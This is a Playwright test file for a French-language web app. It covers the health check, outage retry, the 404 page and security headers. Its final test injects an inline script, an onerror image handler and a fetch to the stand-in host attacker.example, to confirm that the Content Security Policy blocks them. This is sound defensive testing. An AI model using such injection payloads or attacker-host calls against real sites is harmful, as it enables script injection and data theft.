import headers from '../infra/security-headers.json' with { type: 'json' };
import { test as plain } from '@playwright/test';
import { expect, test } from './student.js';

test('the browser reaches the database through the API', async ({ page }) => {
  const problems: string[] = [];
  page.on('console', (message) => message.type() === 'error' && problems.push(message.text()));
  page.on('pageerror', (error) => problems.push(error.message));

  const response = page.waitForResponse('**/api/v1/health/ready');
  await page.goto('/');
  expect((await response).status()).toBe(200);
  await expect(page.getByRole('status')).toHaveText('Service opérationnel');
  await expect(page.getByText(/ni affiliée officiellement à l’OACA/)).toBeVisible();
  await expect(page.locator('html')).toHaveAttribute('lang', 'fr');

  const overflow = await page.evaluate(
    () => document.documentElement.scrollWidth - document.documentElement.clientWidth,
  );
  expect(overflow).toBe(0);
  expect(problems).toEqual([]);
});

test('an outage is reported and can be retried', async ({ page }) => {
  await page.route('**/api/v1/health/ready', (route) => route.abort());
  await page.goto('/');
  await expect(page.getByRole('status')).toHaveText(/Impossible de joindre le service/, {
    timeout: 15_000,
  });
  await page.unroute('**/api/v1/health/ready');
  await page.getByRole('button', { name: 'Réessayer' }).click();
  await expect(page.getByRole('status')).toHaveText('Service opérationnel');
});

test('unknown pages lead back home', async ({ page }) => {
  await page.goto('/inconnue');
  await expect(page.getByRole('heading', { name: 'Page introuvable' })).toBeVisible();
  await page.getByRole('link', { name: 'Retour à l’accueil' }).click();
  await expect(page).toHaveURL('/');
});

// Without the shared check: here the violations are the point.
plain(
  'pages are served with the security headers, and injected scripts do not run',
  async ({ page }) => {
    const served = (await page.goto('/'))!.headers();
    for (const [name, value] of Object.entries(headers)) {
      expect(served[name.toLowerCase()]).toBe(value);
    }
    // What an attacker would do with an injection: an inline script, a handler, another site.
    const ran = await page.evaluate(async () => {
      const violations: string[] = [];
      document.addEventListener('securitypolicyviolation', (event) =>
        violations.push(event.effectiveDirective),
      );
      const script = document.createElement('script');
      script.textContent = 'window.injected = true';
      document.body.append(script);
      document.body.insertAdjacentHTML('beforeend', '<img src="data:," onerror="injected = true">');
      const sent = await fetch('https://attacker.example/').then(
        () => true,
        () => false,
      );
      await new Promise((resolve) => setTimeout(resolve, 300));
      return { injected: 'injected' in window, sent, violations };
    });
    expect(ran).toMatchObject({ injected: false, sent: false });
    expect(ran.violations).toEqual(
      expect.arrayContaining(['script-src-elem', 'script-src-attr', 'connect-src']),
    );
  },
);
